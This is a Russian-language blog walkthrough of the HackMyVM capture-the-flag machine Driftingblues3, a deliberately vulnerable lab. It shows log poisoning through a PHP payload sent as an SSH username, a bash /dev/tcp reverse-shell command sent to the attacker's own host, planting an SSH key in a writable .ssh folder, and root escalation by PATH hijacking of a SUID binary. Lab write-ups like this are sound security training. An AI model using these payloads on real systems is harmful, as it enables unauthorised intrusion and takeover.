---
layout: post
title: Driftingblues3 — разбор машины HackMyVM
date: 2026-12-10 12:00:00
last_modified_at: 2026-12-10 12:00:00
categories:
  - CTF
  - HackMyVM
tags:
  - linux
  - pentest
  - privilege-escalation
  - web-security
  - ctf
  - hackmyvm
description: Получаем полный доступ к машине Driftingblues3 с HackMyVM
---

| Машина            | Автор     | Категория | Платформа |
| ----------------- | --------- | --------- | --------- |
| Driftingblues3    | tasiyanci | Easy      | HackMyVM  |

## Адрес

Находим IP адрес машины с помощью `fping`.

```sh
fping -ag 192.168.122.0/24 2>/dev/null
```

```text
192.168.122.1
192.168.122.18
192.168.122.184
```

Адрес нужной машины: `192.168.122.18`.

## Сканирование портов

Выполним сканирование открытых TCP портов.

```sh
nmap -sV -p- -T4 192.168.122.18
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 21:52 +0300
Nmap scan report for driftingblues (192.168.122.18)
Host is up (0.000063s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
MAC Address: 52:54:00:DB:88:0B (QEMU virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.74 seconds
```

Открыты стандартные порты HTTP и SSH.

## Web

Получим стартовую страницу.

```sh
curl http://192.168.122.18
```

```html
<!DOCTYPE html>
<html>
<body>
<p class="aligncenter">
    <img src="cr.png" height="780" alt="crossroads" class="center">
</p>
<style>
.aligncenter {
    text-align: center;
}
</style>

<h1 class="aligncenter">About Festival</h1>
<p class="aligncenter">Drifting Blues Tech Crossroads Guitar Festival is the best event going to happen in Istanbul. It's a benefit project to fund <a href="https://en.wikipedia.org/wiki/Crossroads_Centre">Crossroads Centre Antigua</a></p>

<h1 class="aligncenter">Performers</h1>
<ul class="aligncenter">
  <li>Eric Clapton</li>
  <li>B.B. King</li>
  <li>Buddy Guy</li>
  <li>Carlos Santana</li>
  <li>David Hidalgo</li>
  <li>Hubert Sumlin</li>
  <li>Jimmie Vaughan</li>
  <li>J.J. Cale</li>
  <li>John Mayer</li>
  <li>Robert Cray</li>
  <li>Steve Vai</li>
  <li>Vince Gill</li>
  <li>..and More</li>
</ul>

<h1 class="aligncenter">Rules for performers</h1>
<p class="aligncenter">Don't forget to bring your Rolex timepieces and Fender guitars. These are essential rules for the event. Only Mr. B.B. can bring their Lucille.</p>

<h1 class="aligncenter">Event Location</h1>
<p class="aligncenter">Across the Maiden's Tower, Uskudar, Istanbul</p>

<h1 class="aligncenter">Tickets</h1>
<p class="aligncenter">You can buy tickets for the event from <a href="/tickets.html">here.</a></p>
</body>
</html>
```

Нам предлагают купить билет на мероприятие по адресу `http://192.168.122.18/tickets.html`.

```sh
curl http://192.168.122.18/tickets.html
```

```html
<!DOCTYPE html>
<html>
<body>
<p class="aligncenter">
    <img src="cr.png" height="780" alt="crossroads" class="center">
</p>
<style>
.aligncenter {
    text-align: center;
}
</style>

<h1 class="aligncenter">Ticket System by Drifting Blues Tech</h1>
<p class="aligncenter">SOLD OUT!!! SORRY FOR INCONVENIENCE!!!</p>
</body>
</html>
```

К сожалению, билеты закончились, и нас лишили возможности попытаться внедрить код через форму.
Попробуем поискать пути.

```sh
gobuster dir -u http://192.168.122.18 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```text
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.122.18
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
privacy              (Status: 301) [Size: 318] [--> http://192.168.122.18/privacy/]
drupal               (Status: 301) [Size: 317] [--> http://192.168.122.18/drupal/]
secret               (Status: 301) [Size: 317] [--> http://192.168.122.18/secret/]
Makefile             (Status: 200) [Size: 11]
wp-admin             (Status: 301) [Size: 319] [--> http://192.168.122.18/wp-admin/]
phpmyadmin           (Status: 301) [Size: 321] [--> http://192.168.122.18/phpmyadmin/]
server-status        (Status: 403) [Size: 279]
Progress: 220558 / 220558 (100.00%)
===============================================================
Finished
===============================================================
```

```sh
feroxbuster -u http://192.168.122.18/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```text
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://192.168.122.18/
 🚩  In-Scope Url          │ 192.168.122.18
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       28w      322c http://192.168.122.18/eventadmins => http://192.168.122.18/eventadmins/
301      GET        9l       28w      318c http://192.168.122.18/privacy => http://192.168.122.18/privacy/
301      GET        9l       28w      317c http://192.168.122.18/drupal => http://192.168.122.18/drupal/
200      GET     7078l    39790w  3674378c http://192.168.122.18/cr.png
200      GET       16l       34w      347c http://192.168.122.18/tickets.html
200      GET       42l      133w     1373c http://192.168.122.18/
301      GET        9l       28w      317c http://192.168.122.18/secret => http://192.168.122.18/secret/
200      GET        1l        1w       11c http://192.168.122.18/Makefile
301      GET        9l       28w      319c http://192.168.122.18/wp-admin => http://192.168.122.18/wp-admin/
200      GET       97l      823w     7345c http://192.168.122.18/wp-admin/readme.html
301      GET        9l       28w      321c http://192.168.122.18/phpmyadmin => http://192.168.122.18/phpmyadmin/
200      GET        1l        3w       20c http://192.168.122.18/secret/devices
[####################] - 44s  1323290/1323290 0s      found:12      errors:74
[####################] - 41s   220546/220546  5387/s  http://192.168.122.18/
[####################] - 41s   220546/220546  5369/s  http://192.168.122.18/eventadmins/
[####################] - 43s   220546/220546  5115/s  http://192.168.122.18/privacy/
[####################] - 42s   220546/220546  5191/s  http://192.168.122.18/drupal/
[####################] - 42s   220546/220546  5264/s  http://192.168.122.18/secret/
[####################] - 1s    220546/220546  430754/s http://192.168.122.18/wp-admin/ => Directory listing (add --scan-dir-listings to scan)
[####################] - 41s   220546/220546  5316/s  http://192.168.122.18/phpmyadmin/
```

Найденные двумя сканерами адреса:

- `http://192.168.122.18/privacy/`
- `http://192.168.122.18/drupal/`
- `http://192.168.122.18/secret/`
- `http://192.168.122.18/Makefile`
- `http://192.168.122.18/wp-admin/`
- `http://192.168.122.18/phpmyadmin/`
- `http://192.168.122.18/eventadmins/`

Посмотрим на содержимое этих страниц.

```sh
curl http://192.168.122.18/privacy/
```

```text
ABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABABAB
```

```sh
curl http://192.168.122.18/drupal/
```

```text
ABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCDABCD
```

```sh
curl http://192.168.122.18/secret/
```

```text
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

```sh
curl http://192.168.122.18/phpmyadmin/
```

```text
ABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABCABC
```

На странице `http://192.168.122.18/wp-admin/` индекс с одним файлом `readme.html`. В этом файле стандартный readme WordPress-а.

Проверим, установлен ли WordPress.

```sh
wpscan --url http://192.168.122.18 --enumerate u
```

```text
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.2.1
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[i] Updating the Database ...
[i] Update completed.


Scan Aborted: The remote website is up, but does not seem to be running WordPress.
```

```sh
wpscan --url http://192.168.122.18/wp-admin/ --enumerate u
```

```text
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.2.1
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________


Scan Aborted: The remote website is up, but does not seem to be running WordPress.
```

WordPress не установлен, и readme является "уткой", как и Makefile.

```sh
curl http://192.168.122.18/Makefile
```

```text
pranked!!!
```

А вот и интересная страница!

```sh
curl http://192.168.122.18/eventadmins/
```

```html
<!DOCTYPE html>
<html>
<body>
<p>man there's a problem with ssh</p>
<p>john said "it's poisonous!!! stay away!!!"</p>
<p>idk if he's mentally challenged</p>
<p>please find and fix it</p>
<p>also check /littlequeenofspades.html</p>
<p>your buddy, buddyG</p>
</body>
</html>
```

Здесь нам дают новый адрес.

```sh
curl http://192.168.122.18/littlequeenofspades.html
```

```html
<!DOCTYPE html>
<html>
<body>
<p>Now, she is a little queen of spades, and the men will not let her be				</p>
<p>Mmmm, she is the little queen of spades, and the men will not let her be             </p>
<p>Everytime she makes a spread, hoo fair brown, cold chill just runs all over me       </p>
<p>I'm gon' get me a gamblin' woman, if the last thing that I do                        </p>
<p>Eee, gon' get me a gamblin' woman, if it's the last thing that I do                  </p>
<p>Well, a man don't need a woman, ooh fair brown, that he got to give all his money to </p>
<p>Everybody say she got a mojo, now she's been usin' that stuff                        </p>
<p>Mmmm, mmmm, 'verybody says she got a mojo, 'cause she been usin' that stuff          </p>
<p>But she got a way trimmin' down, hoo fair brown, and I mean it's most too tough      </p>
<p>Now, little girl, since I am the king, baby, and you is a queen                      </p>
<p>Ooo eee, since I am the king baby, and you is a queen                                </p>
<p>Le's us put our heads together, hoo fair brown, then we can make our money green     </p>
<p style="color:white">aW50cnVkZXI/IEwyRmtiV2x1YzJacGVHbDBMbkJvY0E9PQ==</p>
</html>
```

Помимо текста песни Роберта Джонсона, мы имеем скрытый текст, который мы не увидели бы на странице, так
как он имеет цвет фона. Это base64. Расшифруем.

```sh
echo aW50cnVkZXI/IEwyRmtiV2x1YzJacGVHbDBMbkJvY0E9PQ== | base64 -d
```

```text
intruder? L2FkbWluc2ZpeGl0LnBocA==
```

И снова base64.

```sh
echo L2FkbWluc2ZpeGl0LnBocA== | base64 -d
```

```text
/adminsfixit.php
```

У нас новая страница!

```sh
curl http://192.168.122.18/adminsfixit.php
```

```html
<!DOCTYPE html>
<html>
<body>
<p>#######################################################################</p>
<p>ssh auth log</p>
<p>============</p>
<p>i hope some wacky and uncharacteristic thing would not happen</p>
<p>this job is fucking poisonous and im boutta planck length away from quitting this hoe</p>
<p>-abuzer komurcu</p>
<p>#######################################################################</p>
<p> </p>
<p> </p>
</html>
Dec 13 05:28:28 driftingblues sshd[550]: Server listening on 0.0.0.0 port 22.
Dec 13 05:29:02 driftingblues CRON[785]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:29:02 driftingblues CRON[785]: pam_unix(cron:session): session closed for user root
Dec 13 05:30:01 driftingblues CRON[789]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:30:01 driftingblues CRON[789]: pam_unix(cron:session): session closed for user root
Dec 13 05:31:01 driftingblues CRON[793]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:31:01 driftingblues CRON[793]: pam_unix(cron:session): session closed for user root
Dec 13 05:32:01 driftingblues CRON[797]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:32:01 driftingblues CRON[797]: pam_unix(cron:session): session closed for user root
Dec 13 05:33:01 driftingblues CRON[801]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:33:01 driftingblues CRON[801]: pam_unix(cron:session): session closed for user root
Dec 13 05:34:01 driftingblues CRON[805]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:34:01 driftingblues CRON[805]: pam_unix(cron:session): session closed for user root
Dec 13 05:35:01 driftingblues CRON[809]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:35:01 driftingblues CRON[809]: pam_unix(cron:session): session closed for user root
Dec 13 05:36:01 driftingblues CRON[813]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:36:01 driftingblues CRON[813]: pam_unix(cron:session): session closed for user root
Dec 13 05:37:01 driftingblues CRON[817]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:37:01 driftingblues CRON[817]: pam_unix(cron:session): session closed for user root
Dec 13 05:38:01 driftingblues CRON[821]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:38:01 driftingblues CRON[821]: pam_unix(cron:session): session closed for user root
Dec 13 05:39:01 driftingblues CRON[875]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:39:01 driftingblues CRON[874]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:39:01 driftingblues CRON[874]: pam_unix(cron:session): session closed for user root
Dec 13 05:39:01 driftingblues CRON[875]: pam_unix(cron:session): session closed for user root
Dec 13 05:40:01 driftingblues CRON[880]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:40:01 driftingblues CRON[880]: pam_unix(cron:session): session closed for user root
Dec 13 05:41:01 driftingblues CRON[884]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:41:01 driftingblues CRON[884]: pam_unix(cron:session): session closed for user root
Dec 13 05:42:01 driftingblues CRON[888]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:42:01 driftingblues CRON[888]: pam_unix(cron:session): session closed for user root
Dec 13 05:43:01 driftingblues CRON[892]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:43:01 driftingblues CRON[892]: pam_unix(cron:session): session closed for user root
Dec 13 05:44:01 driftingblues CRON[898]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:44:01 driftingblues CRON[898]: pam_unix(cron:session): session closed for user root
Dec 13 05:45:01 driftingblues CRON[902]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:45:01 driftingblues CRON[902]: pam_unix(cron:session): session closed for user root
Dec 13 05:46:01 driftingblues CRON[906]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:46:01 driftingblues CRON[906]: pam_unix(cron:session): session closed for user root
Dec 13 05:47:01 driftingblues CRON[910]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:47:01 driftingblues CRON[910]: pam_unix(cron:session): session closed for user root
Dec 13 05:48:01 driftingblues CRON[914]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:48:01 driftingblues CRON[914]: pam_unix(cron:session): session closed for user root
Dec 13 05:49:01 driftingblues CRON[918]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:49:01 driftingblues CRON[918]: pam_unix(cron:session): session closed for user root
Dec 13 05:50:01 driftingblues CRON[922]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:50:01 driftingblues CRON[922]: pam_unix(cron:session): session closed for user root
Dec 13 05:51:01 driftingblues CRON[937]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:51:01 driftingblues CRON[937]: pam_unix(cron:session): session closed for user root
Dec 13 05:52:01 driftingblues CRON[941]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:52:01 driftingblues CRON[941]: pam_unix(cron:session): session closed for user root
Dec 13 05:53:01 driftingblues CRON[945]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:53:01 driftingblues CRON[945]: pam_unix(cron:session): session closed for user root
Dec 13 05:54:01 driftingblues CRON[949]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:54:01 driftingblues CRON[949]: pam_unix(cron:session): session closed for user root
Dec 13 05:55:01 driftingblues CRON[953]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:55:01 driftingblues CRON[953]: pam_unix(cron:session): session closed for user root
Dec 13 05:56:01 driftingblues CRON[957]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:56:01 driftingblues CRON[957]: pam_unix(cron:session): session closed for user root
Dec 13 05:57:01 driftingblues CRON[961]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:57:01 driftingblues CRON[961]: pam_unix(cron:session): session closed for user root
Dec 13 05:58:01 driftingblues CRON[965]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:58:01 driftingblues CRON[965]: pam_unix(cron:session): session closed for user root
Dec 13 05:59:01 driftingblues CRON[969]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 05:59:01 driftingblues CRON[969]: pam_unix(cron:session): session closed for user root
Dec 13 06:00:01 driftingblues CRON[973]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 06:00:01 driftingblues CRON[973]: pam_unix(cron:session): session closed for user root
Dec 13 06:01:01 driftingblues CRON[977]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 06:01:01 driftingblues CRON[977]: pam_unix(cron:session): session closed for user root
Dec 13 06:02:01 driftingblues CRON[1030]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 06:02:01 driftingblues CRON[1030]: pam_unix(cron:session): session closed for user root
Dec 13 06:03:01 driftingblues CRON[1034]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 06:03:01 driftingblues CRON[1034]: pam_unix(cron:session): session closed for user root
Dec 13 06:04:01 driftingblues CRON[1039]: pam_unix(cron:session): session opened for user root by (uid=0)
Dec 13 06:04:01 driftingblues CRON[1039]: pam_unix(cron:session): session closed for user root
Dec 13 06:05:01 driftingblues CRON[1043]: pam_unix(cron:session): session opened for user root by (uid=0)
```

Мы видим лог sshd, обновляющийся каждую минуту. Попробуем залогиниться с заведомо неверными данными.

```sh
ssh wronguser@192.168.122.18
```

Добавилась запись

```text
Dec 13 06:37:00 driftingblues sshd[1309]: Connection closed by invalid user wronguser 192.168.122.184 port 57052 [preauth]
Dec 13 06:37:01 driftingblues CRON[1311]: pam_unix(cron:session): session opened for user root by (uid=0)
```

Проверим возможность выполнения произвольного PHP кода.

Так как стандартная команда `ssh` не даёт произвести инъекцию в имени пользователя,

```sh
ssh "<?php print(\"Hello World\"); ?>"@192.168.122.18
```

```text
remote username contains invalid characters
```

воспользуемся metasploit framework.

```sh
msfconsole
```

```text
msf > use auxiliary/scanner/ssh/ssh_login
msf auxiliary(scanner/ssh/ssh_login) > set RHOSTS 192.168.122.18
RHOSTS => 192.168.122.18
msf auxiliary(scanner/ssh/ssh_login) > set PASSWORD 123
PASSWORD => 123
msf auxiliary(scanner/ssh/ssh_login) > set USERNAME <?php print(\"Hello World\"); ?>
USERNAME => <?php echo <p>Hello World</p>; ?>
msf auxiliary(scanner/ssh/ssh_login) > exploit
[*] 192.168.122.18:22     - Starting bruteforce
[*] 192.168.122.18:22 SSH - Testing User/Pass combinations
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

Появляется запись

```text
Dec 13 08:01:17 driftingblues sshd[805]: Connection closed by invalid user Hello World 192.168.122.184 port 34303 [preauth]
```

Значит инъекция работает! Организуем reverse shell.

> Каждая неудачная попытка внедрить инъекцию через имя пользователя роняет страницу навсегда.
> Замучавшись пересоздавать виртуальную машину, я решил внедрить eval аргумента из URL.

```text
msf auxiliary(scanner/ssh/ssh_login) > set USERNAME <?php eval($_GET[\"cmd\"]); ?>
USERNAME => <?php eval($_GET["cmd"]); ?>
msf auxiliary(scanner/ssh/ssh_login) > exploit
[*] 192.168.122.18:22     - Starting bruteforce
[*] 192.168.122.18:22 SSH - Testing User/Pass combinations
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

Проверяем

```sh
curl http://192.168.122.18/adminsfixit.php?cmd=system%28%22id%22%29%3B
```

Получаем в выводе

```text
Dec 13 08:37:14 driftingblues sshd[784]: Invalid user uid=33(www-data) gid=33(www-data) groups=33(www-data)
 from 192.168.122.184 port 40791
Dec 13 08:37:14 driftingblues sshd[784]: Connection closed by invalid user uid=33(www-data) gid=33(www-data) groups=33(www-data)
 192.168.122.184 port 40791 [preauth]
```

Работает!

## Проникновение и эскалация привилегий

Запускаем `natcat` для прослушивания порта `1234`.

```sh
nc -lp 1234
```

И внедряем reverse shell.

```sh
curl http://192.168.122.18/adminsfixit.php?cmd=exec(%22%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%20%2Fdev%2Ftcp%2F192.168.122.184%2F1234%200%3E%261%202%3E%261%27%22)%3B
```

Шелл открыт!

### www-data

Осматриваемся.

```sh
id
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```sh
sudo -l
```

```text
bash: sudo: command not found
```

Никаких прав и `sudo` нет.

```sh
ls -la
```

```text
total 2028
drwxr-xr-x 8 root root    4096 Jan  4  2021 .
drwxr-xr-x 3 root root    4096 Dec 17  2020 ..
-rw-r--r-- 1 root root      11 Jan  4  2021 MANIFEST.MF
-rw-r--r-- 1 root root      11 Jan  4  2021 Makefile
-rw-r--r-- 1 root root    3067 Dec 13 08:48 adminsfixit.php
-rw-r--r-- 1 root root 2014591 Jan  3  2021 cr.png
drwxr-xr-x 2 root root    4096 Jan  4  2021 drupal
drwxr-xr-x 2 root root    4096 Jan  4  2021 eventadmins
-rw-r--r-- 1 root root    1373 Jan  3  2021 index.html
-rw-r--r-- 1 root root    1314 Jan  4  2021 littlequeenofspades.html
drwxr-xr-x 2 root root    4096 Jan  4  2021 phpmyadmin
drwxr-xr-x 2 root root    4096 Jan  4  2021 privacy
-rw-r--r-- 1 root root      37 Jan  3  2021 robots.txt
drwxr-xr-x 2 root root    4096 Jan  4  2021 secret
-rw-r--r-- 1 root root     347 Jan  3  2021 tickets.html
drwxr-xr-x 2 root root    4096 Jan  4  2021 wp-admin
```

Почти всё тут нам уже знакомо, кроме `MANIFEST.MF`, но там `pranked!!!`, как и в `Makefile`.

```sh
ls -la /home
```

```text
total 16
drwxr-xr-x  4 root    root    4096 Jan  4  2021 .
drwxr-xr-x 18 root    root    4096 Dec 17  2020 ..
drwx------  2 root    root    4096 Jan  4  2021 lost+found
drwxr-xr-x  3 robertj robertj 4096 Jan  7  2021 robertj
```

На машине есть пользователь `robertj`.

```sh
ls -la /home/robertj
```

```text
total 16
drwxr-xr-x 3 robertj robertj 4096 Jan  7  2021 .
drwxr-xr-x 4 root    root    4096 Jan  4  2021 ..
drwx---rwx 2 robertj robertj 4096 Jan  4  2021 .ssh
-r-x--
```

Интересно, у нас есть доступ на запись в каталог `/home/robertj/.ssh`. Заглянем внутрь.

```sh
ls -la /home/robertj/.ssh
```

```text
total 8
drwx---rwx 2 robertj robertj 4096 Jan  4  2021 .
drwxr-xr-x 3 robertj robertj 4096 Jan  7  2021 ..
```

Файла `authorized_keys` нет, так что мы можем создать свой.

```sh
echo "[МОЙ ПУБЛИЧНЫЙ КЛЮЧ]" > /home/robertj/.ssh/authorized_keys
```

### robertj

```sh
ssh robertj@192.168.122.18
```

Ключ сработал, мы вошли! Забираем флаг.

```sh
cat user.txt
```

```text
413fc08db21285b1f8abea99040b0280
```

Запустим `linpeas`.

```sh
wget https://github.com/peass-ng/PEASS-ng/releases/download/20261207-ecb2956b/linpeas.sh
bash ./linpeas.sh
```

Скрипт нашёл интересный файл.

```text
-r-sr-s--- 1 root operators 17K Jan  4  2021 /usr/bin/getinfo (Unknown SUID binary!)
```

`/usr/bin/getinfo` выполняется от `root`-а. Запустим его.

```sh
getinfo
```

```text
###################
ip address
###################

1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: enp1s0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 52:54:00:db:88:0b brd ff:ff:ff:ff:ff:ff
    inet 192.168.122.18/24 brd 192.168.122.255 scope global dynamic enp1s0
       valid_lft 3257sec preferred_lft 3257sec
    inet6 fe80::5054:ff:fedb:880b/64 scope link
       valid_lft forever preferred_lft forever
###################
hosts
###################

127.0.0.1       localhost
127.0.1.1       driftingblues

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
###################
os info
###################

Linux driftingblues 4.19.0-13-amd64 #1 SMP Debian 4.19.160-2 (2020-11-28) x86_64 GNU/Linux
```

Последняя строка похожа на вывод `uname`. Заменяем стандартную утилиту `uname` на свою и забираем флаг.

```sh
cat > uname <<EOF
#!/bin/bash
cat /root/root.txt
EOF
chmod 777 uname
PATH=`pwd`:$PATH getinfo
```

```text
###################
ip address
###################

1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: enp1s0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 52:54:00:db:88:0b brd ff:ff:ff:ff:ff:ff
    inet 192.168.122.18/24 brd 192.168.122.255 scope global dynamic enp1s0
       valid_lft 2395sec preferred_lft 2395sec
    inet6 fe80::5054:ff:fedb:880b/64 scope link
       valid_lft forever preferred_lft forever
###################
hosts
###################

127.0.0.1       localhost
127.0.1.1       driftingblues

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
###################
os info
###################

dfb7f604a22928afba370d819b35ec83
```
